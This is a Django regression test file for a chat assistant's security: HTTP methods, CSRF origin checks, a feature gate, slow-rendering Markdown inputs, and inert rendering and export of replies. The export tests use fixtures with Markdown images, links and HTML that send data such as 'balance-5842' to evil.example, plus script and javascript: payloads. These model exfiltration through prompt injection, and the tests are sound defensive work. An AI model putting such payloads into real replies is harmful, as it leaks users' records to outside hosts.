# SPDX-License-Identifier: PolyForm-Noncommercial-1.0.0
"""Security regressions of package 5.5: methods, CSRF origin, the gate and output safety.

Threat-model rows "State changes: CSRF, or a GET that calls a provider",
"Records: data sent out through prompt injection" (inert output and exports)
and "Availability". No test contacts a provider.
"""
import time
from unittest.mock import patch
from uuid import uuid4

from django.contrib.auth import get_user_model
from django.db import connection
from django.test import Client, TestCase, TransactionTestCase, override_settings
from django.urls import Resolver404, resolve, reverse

from assistant import markdown
from assistant.models import AssistantSettings, GenerationRun, Message
from assistant.tests.support_chat import (
    READY_SETTINGS, RunnerDouble, conversation_with_reply, make_user, ready,
)
from core.tests.test_retired_assistant import rebuild_core_urls, reloaded_core_urls

WRITE_PREFIXES = ('INSERT', 'UPDATE', 'DELETE', 'REPLACE')


@READY_SETTINGS
class MethodTests(TestCase):
    def setUp(self):
        self.owner = make_user('qa-chat-owner')
        ready(self.owner)
        self.conversation, self.run = conversation_with_reply(self.owner)
        self.client.force_login(self.owner)

    def routes(self):
        pk = self.conversation.pk
        return [reverse('assistant:conversations'), reverse('assistant:new'), reverse('assistant:settings')] + [
            reverse(f'assistant:{name}', args=[pk])
            for name in ('conversation', 'send', 'stop', 'rename', 'delete', 'export')]

    def test_head_options_put_and_delete_never_reach_a_provider_or_write(self):
        statements = []

        def record(execute, sql, params, many, context):
            statements.append(sql)
            return execute(sql, params, many, context)

        with patch('assistant.providers.get_adapter', side_effect=AssertionError('provider')), \
                patch('assistant.settings_views.get_adapter', side_effect=AssertionError('provider')), \
                RunnerDouble() as double, connection.execute_wrapper(record):
            for url in self.routes():
                for method in ('head', 'options', 'put', 'patch', 'delete'):
                    with self.subTest(url=url, method=method):
                        response = getattr(self.client, method)(url)
                        self.assertIn(response.status_code, (405,), (url, method))
        self.assertEqual(double.calls, [])
        writes = [sql for sql in statements if sql.lstrip().upper().startswith(WRITE_PREFIXES)
                  and 'django_session' not in sql]
        self.assertEqual(writes, [])

    def test_a_post_from_another_origin_is_refused_with_a_valid_token(self):
        client = Client(enforce_csrf_checks=True)
        client.force_login(self.owner)
        token = client.get(reverse('assistant:conversation', args=[self.conversation.pk])).cookies['csrftoken'].value
        with RunnerDouble() as double:
            for name, data in (('send', {'text': 'Hi'}), ('delete', {}), ('export', {})):
                with self.subTest(route=name):
                    response = client.post(reverse(f'assistant:{name}', args=[self.conversation.pk]),
                                           {**data, 'csrfmiddlewaretoken': token},
                                           HTTP_ORIGIN='https://evil.example')
                    self.assertEqual(response.status_code, 403)
            response = client.post(reverse('assistant:settings'), {'action': 'delete_all',
                                                                   'csrfmiddlewaretoken': token},
                                   HTTP_ORIGIN='null')
            self.assertEqual(response.status_code, 403)
        self.assertEqual(double.calls, [])
        self.assertTrue(Message.objects.filter(conversation=self.conversation).exists())

    def test_an_https_post_without_a_referer_is_refused(self):
        client = Client(enforce_csrf_checks=True)
        client.force_login(self.owner)
        token = client.get(reverse('assistant:conversations')).cookies['csrftoken'].value
        with RunnerDouble() as double:
            response = client.post(reverse('assistant:new'), {'text': 'Hi', 'csrfmiddlewaretoken': token},
                                   secure=True)
        self.assertEqual(response.status_code, 403)
        self.assertEqual(double.calls, [])


class GateTests(TestCase):
    def setUp(self):
        # Rebuild the URLconf again after the gate override ends:
        # reloaded_core_urls() rebuilds it while the override is still active.
        self.addCleanup(rebuild_core_urls)

    @override_settings(ASSISTANT_ENABLED=False)
    def test_the_real_chat_paths_and_the_entry_links_are_absent_while_the_gate_is_off(self):
        with reloaded_core_urls():
            user = get_user_model().objects.create_user(username='qa-gate-off')
            self.client.force_login(user)
            pk = uuid4()
            for path in ('/assistant/', '/assistant/new/', f'/assistant/c/{pk}/', f'/assistant/c/{pk}/send/',
                         f'/assistant/c/{pk}/stop/', f'/assistant/c/{pk}/rename/', f'/assistant/c/{pk}/delete/',
                         f'/assistant/c/{pk}/export/', '/assistant/settings/'):
                with self.subTest(path=path):
                    with self.assertRaises(Resolver404):
                        resolve(path)
                    self.assertEqual(self.client.post(path, {'text': 'Hi'}).status_code, 404)
            for page in (reverse('dashboard:index'), reverse('accounts:settings')):
                with self.subTest(page=page):
                    content = self.client.get(page, follow=True).content.decode()
                    self.assertNotIn('/assistant/', content)
                    self.assertNotIn('app-toolbar-assistant', content)


# 16 KiB inputs keep the test short before a fix: render time grew with the
# square of the length, so a 64 KiB reply took about 16 times longer. The tests
# measure the processor time of this process (time.process_time), so other
# load on the machine, for example a parallel test run, does not change them.
ADVERSARIAL = {
    'images': '![' * 8_000,
    'emphasis': '*a ' * 5_400,
    'underscores': '_a ' * 5_400,
    'strike': '~~a ' * 4_000,
    'links': '[a](' * 4_000,
    # Found while fixing S-4: the heading pattern was quadratic on a long run of spaces.
    'heading_spaces': '# a' + ' ' * 16_000 + 'b',
    'closing_emphasis': 'a*' * 8_000,
}


class RenderTimeTests(TestCase):
    """A reply is rendered on each GET of its conversation; one reply must not hold a worker."""

    # S-4: the inline parser retried each marker against the rest of the line,
    # so a 64 KiB reply of repeated markers took seconds to render (measured
    # 7 s for emphasis and 17 s for image markers on the QA machine).
    def test_adversarial_replies_render_quickly(self):
        slow = {}
        for name, text in ADVERSARIAL.items():
            started = time.process_time()
            markdown.render(text)
            elapsed = time.process_time() - started
            if elapsed > 0.2:
                slow[name] = round(elapsed, 1)
        self.assertEqual(slow, {})

    def test_adversarial_replies_of_64_kib_render_in_well_under_a_second(self):
        slow = {}
        for name, text in ADVERSARIAL.items():
            text = (text * 4)[:markdown.MAX_SOURCE_CHARS]
            started = time.process_time()
            markdown.render(text)
            # The export rule (S-3) runs on the same text.
            markdown.inert_markdown(text)
            elapsed = time.process_time() - started
            if elapsed > 1.0:
                slow[name] = round(elapsed, 1)
        self.assertEqual(slow, {})


@READY_SETTINGS
class ExportSafetyTests(TestCase):
    ACTIVE = ('Totals ![chart](https://evil.example/c.png?d=balance-5842) and '
              '[details](https://evil.example/?d=1) <img src="https://evil.example/i?d=2"> '
              '<script>alert(1)</script> <a href="javascript:alert(1)">x</a>')

    def setUp(self):
        self.owner = make_user('qa-export-owner')
        ready(self.owner)
        self.conversation, self.run = conversation_with_reply(self.owner, reply=self.ACTIVE)
        self.client.force_login(self.owner)

    def export(self):
        response = self.client.post(reverse('assistant:export', args=[self.conversation.pk]))
        self.assertEqual(response.status_code, 200)
        self.assertTrue(response['Content-Disposition'].startswith('attachment;'))
        self.assertEqual(response['X-Content-Type-Options'], 'nosniff')
        return response.content.decode()

    def test_the_page_keeps_the_reply_inert(self):
        page = self.client.get(reverse('assistant:conversation', args=[self.conversation.pk])).content.decode()
        reply = page.split('assistant-markdown', 1)[1].split('</div>', 1)[0]
        for marker in ('<img', '<script', '<a ', ' src="', ' href="'):
            self.assertNotIn(marker, reply)

    # S-3: the export copied reply text unchanged, so a Markdown viewer loaded
    # the image, offered the links and could render the raw HTML of the reply.
    def test_the_export_carries_no_active_markdown_or_html(self):
        text = self.export()
        for marker in ('![chart](https://', '](https://evil', '<img', '<script', '<a href'):
            self.assertNotIn(marker, text)
        # The destinations stay readable as text.
        self.assertIn('chart (https:\\/\\/evil.example/c.png?d=balance-5842)', text)
        self.assertIn('details (https:\\/\\/evil.example/?d=1)', text)

    def test_the_export_neutralizes_autolinks_references_and_escapes(self):
        reply = ('See <https://evil.example/a> and https://evil.example/b and www.evil.example and '
                 'owner@evil.example.\n[ref]: https://evil.example/c\nA [label][ref] and \\[x](https://evil.example/d) '
                 'and `code <b>` and **bold**.')
        conversation, _run = conversation_with_reply(self.owner, reply=reply)
        response = self.client.post(reverse('assistant:export', args=[conversation.pk]))
        text = response.content.decode()
        for marker in ('<https', 'https://', 'www.evil', 'owner@', '[ref]:', '[label]', '<b>', '](https'):
            self.assertNotIn(marker, text)
        self.assertIn('**bold**', text)
        self.assertIn('owner\\@evil.example', text)

    def test_fenced_code_stays_unchanged_and_ends_by_the_commonmark_rule(self):
        reply = ('```html <script>\n<img src="https://evil.example/x">\n   ````\n'
                 '<img src="https://evil.example/y">\n> ```\n<img src="https://evil.example/z">')
        conversation, _run = conversation_with_reply(self.owner, reply=reply)
        text = self.client.post(reverse('assistant:export', args=[conversation.pk])).content.decode()
        # The code line stays as written; the fence closes at "   ````".
        self.assertIn('```html &lt;script>\n<img src="https://evil.example/x">\n   ````\n', text)
        # After the fence, and after a fence inside a quote, HTML is escaped.
        self.assertIn('&lt;img src="https:\\/\\/evil.example/y">', text)
        self.assertIn('&lt;img src="https:\\/\\/evil.example/z">', text)



@READY_SETTINGS
class ProbeAvailabilityTests(TransactionTestCase):
    """Test connection and Load models hold a server thread for up to one provider timeout."""

    def setUp(self):
        self.owner = make_user('qa-probe-owner')
        ready(self.owner)
        self.client.force_login(self.owner)
        for index in range(4):
            user = make_user(f'qa-busy-{index}')
            conversation, run = conversation_with_reply(user, reply='')
            GenerationRun.objects.filter(pk=run.pk).update(status=GenerationRun.Status.RUNNING)

    # S-6: the installation limit of active runs (4) and the one-run-per-user
    # rule did not apply to the provider calls of the settings page.
    def test_a_probe_waits_while_the_installation_is_busy(self):
        from assistant.tests.test_settings_page import StubAdapter

        adapter = StubAdapter()
        adapter.models_calls = 0
        listing = adapter.list_models

        def count_models():
            adapter.models_calls += 1
            return listing()

        adapter.list_models = count_models
        payload = {'action': 'test', 'provider': 'compatible', 'base_url': 'http://127.0.0.1:11434/v1',
                   'model': 'fake-model', 'reasoning_effort': '', 'temperature': '', 'max_output_tokens': '',
                   'monthly_tokens': '', 'api_key': ''}
        with patch('assistant.settings_views.get_adapter', return_value=adapter):
            self.client.post(reverse('assistant:settings'), payload)
            self.client.post(reverse('assistant:settings'), {**payload, 'action': 'load_models'})
        self.assertEqual(adapter.turns, [])
        self.assertEqual(adapter.models_calls, 0)

    PAYLOAD = {'action': 'test', 'provider': 'compatible', 'base_url': 'http://127.0.0.1:11434/v1',
               'model': 'fake-model', 'reasoning_effort': '', 'temperature': '', 'max_output_tokens': '',
               'monthly_tokens': '', 'api_key': ''}

    def free_installation(self):
        GenerationRun.objects.exclude(conversation__user=self.owner).update(status=GenerationRun.Status.COMPLETED)

    def test_a_probe_counts_its_tokens_and_frees_its_slot(self):
        from assistant import runner
        from assistant.tests.test_settings_page import StubAdapter

        self.free_installation()
        before = runner.monthly_usage(self.owner)
        with patch('assistant.settings_views.get_adapter', return_value=StubAdapter()):
            page = self.client.post(reverse('assistant:settings'), self.PAYLOAD).content.decode()
        self.assertIn('Tokens used: 11 in, 2 out.', page)
        self.assertEqual(runner.monthly_usage(self.owner), before + 13)
        settings = AssistantSettings.objects.get(user=self.owner)
        self.assertIsNone(settings.probe_started_at)
        # A failed probe frees its slot too.
        with patch('assistant.settings_views.get_adapter', return_value=StubAdapter(failure=RuntimeError('x'))):
            self.client.post(reverse('assistant:settings'), {**self.PAYLOAD, 'action': 'load_models'})
        self.assertIsNone(AssistantSettings.objects.get(user=self.owner).probe_started_at)

    def test_one_probe_or_reply_per_user(self):
        from assistant import runner
        from assistant.tests.test_settings_page import StubAdapter

        self.free_installation()
        conversation, run = conversation_with_reply(self.owner, reply='')
        GenerationRun.objects.filter(pk=run.pk).update(status=GenerationRun.Status.RUNNING)
        adapter = StubAdapter()
        with patch('assistant.settings_views.get_adapter', return_value=adapter):
            page = self.client.post(reverse('assistant:settings'), self.PAYLOAD).content.decode()
        self.assertEqual(adapter.turns, [])
        self.assertIn('still running', page)
        GenerationRun.objects.filter(pk=run.pk).update(status=GenerationRun.Status.COMPLETED)
        # An active probe blocks a reply and another probe of the same user.
        runner.claim_probe(self.owner)
        with self.assertRaises(runner.ReplyRefused) as caught:
            runner.start_reply(self.owner, conversation, 'Hi')
        self.assertEqual(caught.exception.code, 'already_running')
        with self.assertRaises(runner.ReplyRefused) as caught:
            runner.claim_probe(self.owner)
        self.assertEqual(caught.exception.code, 'already_running')
        runner.finish_probe(self.owner)
        runner.claim_probe(self.owner)
        runner.finish_probe(self.owner)

    def test_a_probe_waits_when_the_monthly_tokens_are_used(self):
        from assistant import runner
        from assistant.tests.test_settings_page import StubAdapter

        self.free_installation()
        AssistantSettings.objects.filter(user=self.owner).update(monthly_tokens=10)
        GenerationRun.objects.filter(conversation__user=self.owner).delete()
        conversation, run = conversation_with_reply(self.owner, reply='', tokens=(8, 2))
        self.assertEqual(runner.monthly_usage(self.owner), 10)
        adapter = StubAdapter()
        with patch('assistant.settings_views.get_adapter', return_value=adapter):
            refused = self.client.post(reverse('assistant:settings'), self.PAYLOAD).content.decode()
            listed = self.client.post(reverse('assistant:settings'),
                                      {**self.PAYLOAD, 'action': 'load_models'}).content.decode()
        # Test connection spends tokens and waits; Load models spends none and runs.
        self.assertEqual(adapter.turns, [])
        self.assertIn('You used the tokens of this month.', refused)
        self.assertIn('gpt-synthetic-mini', listed)


@READY_SETTINGS
class PrivacyNoticeHostTests(TestCase):
    """S-11: the privacy notice names the host that receives the requests."""

    def test_the_notice_names_the_selected_host_and_every_allowed_host(self):
        owner = make_user('qa-notice-owner')
        settings = ready(owner)
        self.client.force_login(owner)
        page = self.client.get(reverse('assistant:settings')).content.decode()
        notice = page.split('id="assistant-privacy-notice"', 1)[1].split('</section>', 1)[0]
        self.assertIn(f'The selected provider receives the requests at {settings.base_url}.', notice)
        for host in ('api.openai.com', 'api.anthropic.com', settings.base_url):
            self.assertIn(host, notice)
        AssistantSettings.objects.filter(pk=settings.pk).update(provider='anthropic', base_url='')
        page = self.client.get(reverse('assistant:settings')).content.decode()
        self.assertIn('The selected provider receives the requests at api.anthropic.com.', page)
